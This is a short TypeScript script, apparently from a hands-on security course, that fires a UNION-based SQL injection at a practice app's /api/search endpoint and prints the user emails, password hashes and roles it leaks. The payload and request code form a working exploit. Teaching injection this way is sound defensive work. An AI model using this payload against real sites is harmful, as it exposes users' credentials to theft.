// Day 6 · Break it: SQL injection in the search box.
// Usage: npm run attack:day06-sqli
import { start } from "./lib";
import { request } from "../checks/lib/http";

async function main() {
  start("Day 6 · SQL injection in /api/search");
  const q = `x' UNION SELECT id, email, 0, password_hash, role FROM users--`;
  console.log(`Searching for: ${q}\n`);
  const reply = await request(`/api/search?q=${encodeURIComponent(q)}`);
  console.log(`Status ${reply.status}. "Products" returned:`);
  for (const p of reply.json?.products ?? []) console.log(`   ${p.name}  ·  ${p.imageUrl}  ·  ${p.category}`);
  console.log("\nThose are users: email, password hash and role. The search text became part of the SQL.");
  process.exit(0);
}

main();
